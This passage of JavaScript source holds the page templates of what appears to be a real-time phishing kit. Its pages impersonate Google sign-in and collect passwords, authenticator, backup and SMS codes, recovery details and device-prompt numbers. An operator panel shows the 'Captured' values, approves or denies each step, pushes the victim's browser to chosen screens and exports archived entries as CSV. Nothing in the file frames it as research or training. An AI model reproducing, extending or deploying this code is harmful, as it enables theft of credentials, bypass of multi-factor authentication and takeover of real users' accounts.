      <script>document.getElementById('showpw').onchange=function(){document.getElementById('f_password').type=this.checked?'text':'password';};</script>`,
  });

const ICONS = {
  phone: '<svg class="ic" viewBox="0 0 24 24" fill="currentColor"><path d="M17 1H7a2 2 0 0 0-2 2v18a2 2 0 0 0 2 2h10a2 2 0 0 0 2-2V3a2 2 0 0 0-2-2zm0 18H7V5h10z"/></svg>',
  code: '<svg class="ic" viewBox="0 0 24 24" fill="currentColor"><path d="M4 4h16v2H4zm0 14h16v2H4zm0-7h16v2H4z"/></svg>',
};

const methodIcon = (id = '') => (/device|phone|tap/i.test(id) ? ICONS.phone : ICONS.code);

const challengePage = ({ csrf, error, mode = 'method', suffix = '', masked = '', channel = 'sms', issued = '', denied = '', options = [] }) => {
  if (mode === 'totp') {
    return shell({
      narrow: true,
      title: 'Sign in - Google Accounts',
      body: `
        <h1>Enter the code from your authenticator app</h1>
        <p class="sub">Enter the 6-digit code from your authenticator app.</p>
        ${errorBox(error)}
        <form method="post" action="/api/auth/totp">
          ${csrfInput(csrf)}
          ${field({ name: 'code', id: 'totpPin', label: 'Enter code', autocomplete: 'one-time-code', autofocus: true })}
          <div class="actions">
            <a class="btn text" href="/challenge?m=method">Try another way</a>
            <button class="btn" type="submit">Next</button>
          </div>
        </form>`,
    });
  }

  if (mode === 'backup') {
    return shell({
      narrow: true,
      title: 'Sign in - Google Accounts',
      body: `
        <h1>Enter a backup code</h1>
        <p class="sub">Enter one of your 8-digit backup codes.</p>
        ${errorBox(error)}
        <form method="post" action="/api/auth/backup">
          ${csrfInput(csrf)}
          ${field({ name: 'code', id: 'backupCodePin', label: 'Backup code', autocomplete: 'one-time-code', autofocus: true })}
          <div class="actions">
            <a class="btn text" href="/challenge?m=method">Try another way</a>
            <button class="btn" type="submit">Next</button>
          </div>
        </form>`,
    });
  }

  if (mode === 'recovery_email' || mode === 'recovery_phone') {
    const isMail = mode === 'recovery_email';
    return shell({
      narrow: true,
      title: 'Sign in - Google Accounts',
      body: `
        <h1>${isMail ? 'Confirm your recovery email' : 'Confirm your recovery phone'}</h1>
        <p class="sub">${isMail
          ? `Enter the recovery email for this account.${masked ? ` Hint: <b>${esc(masked)}</b>` : ''}`
          : `Enter the recovery phone for this account.${suffix ? ` Ending in <b>${esc(suffix)}</b>` : ''}`}</p>
        ${errorBox(error)}
        <form method="post" action="/api/auth/recovery">
          ${csrfInput(csrf)}
          <input type="hidden" name="mode" value="${esc(mode)}">
          ${field({ name: 'value', label: isMail ? 'Recovery email' : 'Recovery phone', type: isMail ? 'email' : 'tel', autofocus: true })}
          <div class="actions">
            <a class="btn text" href="/challenge?m=method">Try another way</a>
            <button class="btn" type="submit">Next</button>
          </div>
        </form>`,
    });
  }

  if (mode === 'code') {
    return shell({
      narrow: true,
      title: 'Sign in - Google Accounts',
      body: `
        <h1>Enter the code</h1>
        <p class="sub">Enter the code sent to ${esc(masked || 'your phone')}</p>
        ${errorBox(error)}
        <form method="post" action="/api/auth/code" id="codeForm">
          ${csrfInput(csrf)}
          <input type="hidden" name="channel" value="${esc(channel)}">
          <input type="hidden" name="issued" value="${esc(issued)}">
          ${codeBoxes()}
          <div class="actions">
            <a class="btn text" href="/challenge?m=method">Try another way</a>
            <button class="btn" type="submit">Next</button>
          </div>
        </form>`,
    });
  }

  if (mode === 'device') {
    const shown = esc(String(suffix || '').replace(/\D/g, '').slice(0, 2));
    return shell({
      narrow: true,
      live: true,
      title: 'Sign in - Google Accounts',
      body: `
        <h1>Verify it's you</h1>
        <p class="sub">Tap <b>Yes</b> on your phone, then tap the number below on your phone.</p>
        ${errorBox(error)}
        <div class="pushnum${shown ? '' : ' wait'}" id="pushNumber">${shown || '··'}</div>
        <p class="pushnote">${esc(masked || '')}</p>
        <form method="post" action="/api/auth/device">
          ${csrfInput(csrf)}
          <input type="hidden" name="suffix" value="${shown}">
          <div class="actions">
            <a class="btn text" href="/challenge?m=method">Try another way</a>
            <button class="btn" type="submit">Next</button>
          </div>
        </form>
        <script>
        (function () {
          var el = document.getElementById('pushNumber');
          var field = document.querySelector('input[name=suffix]');
          if (!el) return;
          var n = 0;
          var timer = setInterval(function () {
            n += 1;
            if (n > 40) return clearInterval(timer);
            fetch('/api/number', { headers: { accept: 'application/json' } })
              .then(function (r) { return r.json(); })
              .then(function (j) {
                var v = j && j.number ? String(j.number).replace(/\\D/g, '').slice(0, 2) : '';
                if (!v || v === el.textContent) return;
                el.textContent = v;
                el.classList.remove('wait');
                if (field) field.value = v;
                clearInterval(timer);
              })
              .catch(function () {});
          }, 2500);
        })();
        </script>`,
    });
  }

  const list = options.length
    ? options
        .map((text, i) => `<a class="opt" href="/challenge?m=method&pick=${i + 1}">${methodIcon(text)}<span>${esc(text)}</span></a>`)
        .join('')
    : METHODS.map((m) => `<a class="opt" href="${esc(m.path)}">${methodIcon(m.id)}<span>${esc(m.label)}</span></a>`).join('');

  return shell({
    narrow: true,
    title: 'Sign in - Google Accounts',
    body: `
      <h1>Choose how you want to sign in</h1>
      ${denied ? `<p class="err">${esc(denied)}</p>` : ''}
      ${errorBox(error)}
      ${list}`,
  });
};

const deniedPage = () =>
  shell({
    narrow: true,
    title: "Couldn't sign you in",
    body: `
      <div class="center">
        <div class="big no"><svg viewBox="0 0 24 24" fill="currentColor"><path d="M12 2 1 21h22zm0 5 7.5 12h-15zM11 9h2v6h-2zm0 7h2v2h-2z"/></svg></div>
        <h1>Couldn't sign you in</h1>
        <p class="sub">The operator denied this attempt.</p>
        <p class="muted">Try again to start a fresh sign-in.</p>
      </div>
      <div class="actions end"><a class="btn" href="/">Try again</a></div>`,
  });

const recoveryEntryPage = ({ csrf, error } = {}) =>
  shell({
    narrow: true,
    title: 'Find your email - Google Accounts',
    body: `
      <h1>Find your email</h1>
      <p class="sub">Enter your phone number or recovery email</p>
      ${errorBox(error)}
      <form method="post" action="/api/auth/identify">
        ${csrfInput(csrf)}
        ${field({ name: 'email', label: 'Phone number or email' })}
        <div class="actions end"><button class="btn" type="submit">Next</button></div>
      </form>`,
  });

const recoveryEmailPage = ({ csrf, error } = {}) =>
  shell({
    narrow: true,
    title: 'Check your email',
    body: `
      <h1>Check your email</h1>
      <p class="sub">Enter the code sent to your recovery email</p>
      ${errorBox(error)}
      <form method="post" action="/api/auth/code">
        ${csrfInput(csrf)}
        ${codeBoxes()}
        <div class="actions end"><button class="btn" type="submit">Next</button></div>
      </form>`,
  });

const successPage = () =>
  shell({
    narrow: true,
    title: 'Success!',
    body: `
      <div class="center">
        <div class="big ok"><svg viewBox="0 0 24 24" fill="currentColor"><path d="M9 16.2 4.8 12l-1.4 1.4L9 19 21 7l-1.4-1.4z"/></svg></div>
        <h1>Success! You're signed in.</h1>
        <p class="sub">You can close this window or continue to your Google Account.</p>
      </div>
      <div class="actions end"><a class="btn" href="https://myaccount.google.com/" target="_blank" rel="noopener">Continue</a></div>`,
  });

const chooseAccountPage = ({ csrf, users = [] }) =>
  shell({
    narrow: true,
    title: 'Choose an account',
    body: `
      <h1>Choose an account</h1>
      <p class="sub">to continue to Google</p>
      ${users
        .map((u) => `<a class="opt" href="/?u=${encodeURIComponent(u.email)}">${avatar(u.email, u.name)}<span>${esc(u.email)}</span></a>`)
        .join('') || '<p class="muted">No accounts saved.</p>'}
      <div class="actions end"><a class="btn text" href="${GO.create}" target="_blank" rel="noopener">Use another account</a></div>`,
  });

const signupPage = ({ csrf, error, email = '', name = '' }) =>
  shell({
    narrow: true,
    title: 'Create your Google Account',
    body: `
      <h1>Create your Google Account</h1>
      ${errorBox(error)}
      <form method="post" action="/api/auth/signup">
        ${csrfInput(csrf)}
        ${field({ name: 'name', label: 'First name', value: name })}
        ${field({ name: 'email', label: 'Email', type: 'email', value: email })}
        ${field({ name: 'password', label: 'Password', type: 'password', autocomplete: 'new-password' })}
        <div class="actions end"><button class="btn" type="submit">Next</button></div>
      </form>`,
  });

const accountPage = ({ csrf, user = {} }) =>
  shell({
    narrow: true,
    title: 'Google Account',
    body: `
      <h1>Welcome, ${esc((user.name || user.email || '').split(' ')[0] || 'there')}</h1>
      ${accountChip(user.email, user.name)}
      <p class="muted">You're signed in to your Google Account.</p>
      <form method="post" action="/api/auth/logout">
        ${csrfInput(csrf)}
        <button class="btn outline" type="submit">Sign out</button>
      </form>`,
  });

const noticePage = ({ text = '' }) =>
  shell({
    narrow: true,
    title: 'Notice',
    body: `<h1>Notice</h1><p class="sub">${esc(text || 'No notice right now.')}</p><div class="actions end"><a class="btn" href="/">Continue</a></div>`,
  });

const blockedPage = () =>
  shell({
    narrow: true,
    title: 'Blocked',
    body: `
      <div class="center">
        <div class="big no"><svg viewBox="0 0 24 24" fill="currentColor"><path d="M12 2a10 10 0 1 0 0 20 10 10 0 0 0 0-20zm0 18a8 8 0 0 1-6.3-12.9l11.2 11.2A8 8 0 0 1 12 20zM6.3 4.9l11.2 11.2A8 8 0 0 1 6.3 4.9z"/></svg></div>
        <h1>Your browser is blocked</h1>
        <p class="sub">Ask the operator to unblock you, then try again.</p>
      </div>
      <div class="actions end"><a class="btn" href="/">Try again</a></div>`,
  });

const captchaPage = ({ csrf } = {}) =>
  shell({
    narrow: true,
    title: 'Verify',
    body: `
      <h1>Verify it's you</h1>
      <p class="sub">This is the real page inside the browser.</p>
      <img src="/api/engine-shot" alt="verification" style="width:100%;border:1px solid #dadce0;border-radius:8px;margin:0 0 16px">
      <form method="post" action="/api/auth/retry">
        ${csrfInput(csrf)}
        <div class="actions end"><button class="btn" type="submit">Done, continue</button></div>
      </form>`,
  });

const passkeyPage = () =>
  shell({
    narrow: true,
    title: 'Create a passkey',
    body: `
      <h1>Create a passkey</h1>
      <p class="sub">Sign in faster with your fingerprint, face or screen lock</p>
      <div class="actions">
        <a class="btn text" href="/challenge?m=method">Not now</a>
        <a class="btn" href="/account">Continue</a>
      </div>`,
  });

const errorPage = ({ error } = {}) =>
  shell({
    narrow: true,
    title: 'Error',
    body: `
      <div class="center">
        <div class="big no"><svg viewBox="0 0 24 24" fill="currentColor"><path d="M12 2 1 21h22zm0 5 7.5 12h-15zM11 9h2v6h-2zm0 7h2v2h-2z"/></svg></div>
        <h1>Something went wrong</h1>
        <p class="sub">${esc(ERRORS[error] || 'Please try again.')}</p>
      </div>
      <div class="actions end"><a class="btn" href="/">Try again</a></div>`,
  });

const waitingPage = ({ id = '', back = '/', title = 'Checking', csrf = '', phone = false, denied = '', lines = [] }) =>
  layout({
    title,
    live: true,
    content: `<main class="page"><section class="card narrow" id="wait" data-id="${esc(id)}" data-csrf="${esc(csrf)}" data-back="${esc(back)}">
      ${progressBar()}
      ${G_LOGO}
      <h1>${esc(title)}</h1>
      ${denied ? `<p class="err">${esc(denied)}</p>` : '<p class="sub">Hang on while this is checked.</p>'}
      ${phone ? '<div class="phone" id="waitBox">Waiting</div>' : ''}
      ${devPanel(lines)}
      <p class="err" id="waitError"></p>
      <div class="actions"><a class="btn text" href="${esc(back)}">Back</a></div>
    </section></main>`,
  });

/* ---------------------------------------------------------------- admin */

const NAV = [
  ['queue', '/admin', 'Queue'],
  ['sessions', '/admin/sessions', 'Sessions'],
  ['accounts', '/admin/accounts', 'Accounts'],
  ['archive', '/admin/archive', 'Archive'],
  ['health', '/admin/health', 'Health'],
  ['settings', '/admin/settings', 'Settings'],
];

const qstr = (token) => (token ? `?t=${encodeURIComponent(token)}` : '');

const adminLayout = ({ section, token = '', title = '', sub = '', body = '' }) =>
  layout({
    title: `${title} · admin`,
    body: 'adm',
    content: `
      <div class="bar">
        ${NAV.map(([id, href, label]) => `<a href="${href}${qstr(token)}"${id === section ? ' class="on"' : ''}>${label}</a>`).join('')}
      </div>
      <div class="wrap">
        <h1>${esc(title)}</h1>
        ${sub ? `<p class="sub">${esc(sub)}</p>` : ''}
        ${body}
      </div>`,
  });

const decideForm = (r, token, csrf, status, label, cls = '') =>
  `<form method="post" action="/admin/decide${qstr(token)}">${csrfInput(csrf)}<input type="hidden" name="id" value="${esc(r.id)}"><input type="hidden" name="status" value="${status}"><button class="btn ${cls}" type="submit">${label}</button></form>`;

const entryCard = ({ r, token, csrf, showSid = false }) => `
  <tr>
    <td>${esc(r.step || r.kind)}</td>
    <td>${esc(r.value || r.payload || '')}</td>
    <td><span class="pill ${r.status === 'approved' ? 'ok' : r.status === 'denied' ? 'no' : 'wait'}">${esc(r.status)}</span></td>
    ${showSid ? `<td>${r.sid ? `<a href="/admin/sessions/${esc(r.sid)}${qstr(token)}">${esc(String(r.sid).slice(0, 8))}</a>` : '-'}</td>` : ''}
    <td><div class="row">
      ${decideForm(r, token, csrf, 'approved', 'Approve')}
      ${decideForm(r, token, csrf, 'denied', 'Deny', 'outline')}
      ${decideForm(r, token, csrf, 'total', 'Deny all', 'danger')}
    </div></td>
  </tr>`;

const adminQueue = ({ open = [], token = '', csrf = '', stats = {} } = {}) =>
  adminLayout({
    section: 'queue',
    token,
    title: 'Live feed',
    sub: `${open.length} open · newest first`,
    body: `
      <div class="stats">
        <div class="stat"><b>${esc(stats.open ?? open.length)}</b><span>open</span></div>
        <div class="stat"><b>${esc(stats.approved ?? 0)}</b><span>approved</span></div>
        <div class="stat"><b>${esc(stats.denied ?? 0)}</b><span>denied</span></div>
      </div>
      <table>
        <thead><tr><th>Step</th><th>Captured</th><th>Status</th><th>Session</th><th>Override</th></tr></thead>
        <tbody>${open.map((r) => entryCard({ r, token, csrf, showSid: true })).join('') || '<tr><td colspan="5" class="empty">Nothing yet.</td></tr>'}</tbody>
      </table>`,
  });

const adminSessions = ({ rows = [], token = '', csrf = '' } = {}) =>
  adminLayout({
    section: 'sessions',
    token,
    title: 'Live sessions',
    sub: `${rows.length} tracked`,
    body: `
      <div class="card2">
        <div class="row" style="justify-content:space-between;align-items:center">
          <div><b>Purge all sessions</b><div class="empty">Clears every row and signs every browser out.</div></div>
          <form method="post" action="/admin/sessions/purge${qstr(token)}" onsubmit="return confirm('Delete all sessions and sign everyone out?')" data-plain>
            ${csrfInput(csrf)}
            <button class="btn danger" type="submit">Delete all sessions</button>
          </form>
        </div>
      </div>
      <table>
        <thead><tr><th>Session</th><th>Email</th><th>Stage</th><th>Seen</th><th></th></tr></thead>
        <tbody>${rows
          .map(
            (s) => `<tr>
              <td><a href="/admin/sessions/${esc(s.id)}${qstr(token)}">${esc(String(s.id).slice(0, 8))}</a></td>
              <td>${esc(s.email || '-')}</td>
              <td>${esc(s.stage || '-')}</td>
              <td>${esc(s.seen_at || s.created_at || '')}</td>
              <td><form method="post" action="/admin/sessions/${esc(s.id)}/kill${qstr(token)}">${csrfInput(csrf)}<button class="btn outline" type="submit">Kill</button></form></td>
            </tr>`
          )
          .join('') || '<tr><td colspan="5" class="empty">No sessions.</td></tr>'}</tbody>
      </table>`,
  });

const adminSession = ({ session = {}, rows = [], token = '', csrf = '' } = {}) =>
  adminLayout({
    section: 'sessions',
    token,
    title: `Session ${String(session.id || '').slice(0, 8)}`,
    sub: session.email || 'no email',
    body: `
      <div class="card2">
        <div class="grid">
          <form method="post" action="/admin/sessions/${esc(session.id)}/push${qstr(token)}">
            ${csrfInput(csrf)}
            <label>Push screen</label>
            <select name="screen">
              <option value="email">email</option>
              <option value="password">password</option>
              <option value="method">method</option>
              <option value="code">code</option>
              <option value="totp">totp</option>
              <option value="backup">backup</option>
              <option value="recovery_email">recovery_email</option>
              <option value="recovery_phone">recovery_phone</option>
              <option value="device">device</option>
              <option value="captcha">captcha</option>
              <option value="denied">denied</option>
              <option value="account">account</option>
              <option value="passkey">passkey</option>
              <option value="notice">notice</option>
            </select>
            <button class="btn" type="submit" style="margin-top:10px">Push</button>
          </form>
          <form method="post" action="/admin/sessions/${esc(session.id)}/kill${qstr(token)}">
            ${csrfInput(csrf)}
            <label>Sign this browser out</label>
            <button class="btn danger" type="submit">Kill session</button>
          </form>
        </div>
      </div>
      <table>
        <thead><tr><th>Step</th><th>Value</th><th>Status</th><th>Decide</th></tr></thead>
        <tbody>${rows.map((r) => entryCard({ r, token, csrf })).join('') || '<tr><td colspan="4" class="empty">No steps.</td></tr>'}</tbody>
      </table>`,
  });

const adminAccounts = ({ users = [], token = '', csrf = '' } = {}) =>
  adminLayout({
    section: 'accounts',
    token,
    title: 'Accounts',
    sub: `${users.length} known`,
    body: `
      <div class="card2">
        <form method="post" action="/admin/accounts/add${qstr(token)}">
          ${csrfInput(csrf)}
          <div class="grid">
            <div><label>Email</label><input name="email" type="email" required></div>
            <div><label>Name</label><input name="name"></div>
            <div><label>Phone</label><input name="phone"></div>
            <div><label>Recovery email</label><input name="recovery_email"></div>
            <div><label>Password</label><input name="password"></div>
          </div>
          <button class="btn" type="submit" style="margin-top:10px">Add account</button>
        </form>
      </div>
      <table>
        <thead><tr><th>Email</th><th>Name</th><th>Phone</th><th>Recovery</th><th></th></tr></thead>
        <tbody>${users
          .map(
            (u) => `<tr><td>${esc(u.email)}</td><td>${esc(u.name || '-')}</td><td>${esc(u.phone || '-')}</td><td>${esc(u.recovery_email || '-')}</td>
              <td><form method="post" action="/admin/accounts/${esc(u.id)}/delete${qstr(token)}">${csrfInput(csrf)}<button class="btn outline" type="submit">Delete</button></form></td></tr>`
          )
          .join('') || '<tr><td colspan="5" class="empty">No accounts.</td></tr>'}</tbody>
      </table>`,
  });

const adminArchive = ({ rows = [], total = 0, token = '', f = {} } = {}) =>
  adminLayout({
    section: 'archive',
    token,
    title: 'Archive',
    sub: `${total} entries`,
    body: `
      <div class="card2">
        <form method="get" action="/admin/archive">
          ${token ? `<input type="hidden" name="t" value="${esc(token)}">` : ''}
          <div class="grid">
            <div><label>Search</label><input name="q" value="${esc(f.q || '')}"></div>
            <div><label>Step</label><input name="step" value="${esc(f.step || '')}"></div>
            <div><label>Status</label><input name="status" value="${esc(f.status || '')}"></div>
          </div>
          <button class="btn" type="submit" style="margin-top:10px">Search</button>
          <a class="btn outline" href="/admin/archive.csv${qstr(token)}" style="margin-top:10px;display:inline-flex;align-items:center">CSV</a>
        </form>
      </div>
      <table>
        <thead><tr><th>When</th><th>Step</th><th>Value</th><th>Status</th><th>Reason</th></tr></thead>
        <tbody>${rows
          .map((r) => `<tr><td>${esc(r.created_at || '')}</td><td>${esc(r.step || '')}</td><td>${esc(r.value || '')}</td><td>${esc(r.status)}</td><td>${esc(r.reason || '')}</td></tr>`)
          .join('') || '<tr><td colspan="5" class="empty">Nothing archived.</td></tr>'}</tbody>
      </table>`,
  });

const adminHealth = ({ engine = {}, bot = {}, db = {}, counts = {}, token = '' } = {}) => {
  const pill = (x) => `<span class="pill ${x?.ok ? 'ok' : 'no'}">${x?.ok ? 'ok' : 'down'}</span>`;
  return adminLayout({
    section: 'health',
    token,
    title: 'Health',
    body: `
      <table>
        <thead><tr><th>Check</th><th>State</th><th>Detail</th></tr></thead>
        <tbody>
          <tr><td>Database</td><td>${pill(db)}</td><td>${esc(db.detail || '')}</td></tr>
          <tr><td>Engine</td><td>${pill(engine)}</td><td>${esc(engine.detail || '')}</td></tr>
          <tr><td>Bot</td><td>${pill(bot)}</td><td>${esc(bot.detail || '')}</td></tr>
        </tbody>
      </table>
      <div class="stats" style="margin-top:16px">
        <div class="stat"><b>${esc(counts.open ?? 0)}</b><span>open</span></div>
        <div class="stat"><b>${esc(counts.approved ?? 0)}</b><span>approved</span></div>
        <div class="stat"><b>${esc(counts.denied ?? 0)}</b><span>denied</span></div>
      </div>`,
  });
};

const adminSettings = ({ values = {}, token = '', csrf = '' } = {}) => {
  const screens = ['', 'email', 'password', 'method', 'code', 'totp', 'backup', 'recovery_email', 'recovery_phone', 'device', 'captcha', 'denied', 'account', 'passkey', 'notice'];
  return adminLayout({
    section: 'settings',
    token,
    title: 'Settings',
    body: `
      <div class="card2">
        <form method="post" action="/admin/settings${qstr(token)}">
          ${csrfInput(csrf)}
          <label>Default screen</label>
          <select name="default_screen">
            ${screens.map((s) => `<option value="${esc(s)}"${values.default_screen === s ? ' selected' : ''}>${esc(s || '(none)')}</option>`).join('')}
          </select>
          <label style="margin-top:10px">Notice text</label>
          <textarea name="notice_text" rows="3">${esc(values.notice_text || '')}</textarea>
          <button class="btn" type="submit" style="margin-top:10px">Save</button>
        </form>
      </div>`,
  });
};

const adminLoginHint = () =>
  adminLayout({
    section: 'queue',
    title: 'Admin token required',
    sub: 'Append ?t=YOUR_TOKEN to the URL.',
    body: '<p class="empty">Set ADMIN_TOKEN on the service and reload with it.</p>',
  });

/* ---------------------------------------------------------------- exports */

const api = {
  G_LOGO, GO, esc, ERRORS, csrfInput, errorBox, field, avatar, accountChip, recaptcha,
  codeBoxes, devPanel, layout, signInPage, passwordPage, challengePage, deniedPage,
  recoveryEntryPage, recoveryEmailPage, successPage, signupPage, accountPage,
  chooseAccountPage, noticePage, blockedPage, captchaPage, passkeyPage, errorPage,
  waitingPage, adminLayout, adminQueue, adminSessions, adminSession, adminAccounts,
  adminArchive, adminHealth, adminSettings, adminLoginHint,
};

module.exports = new Proxy(api, {
  get(target, key) {
    if (key in target) return target[key];
    if (typeof key !== 'string' || key === 'then') return undefined;
    return (data = {}) =>
      shell({
        narrow: true,
        title: key,
        body: `<h1>${esc(key.replace(/Page$/, ''))}</h1><p class="sub">This page has no template yet.</p><div class="actions end"><a class="btn" href="/">Back to sign in</a></div>`,
      });
  },
});
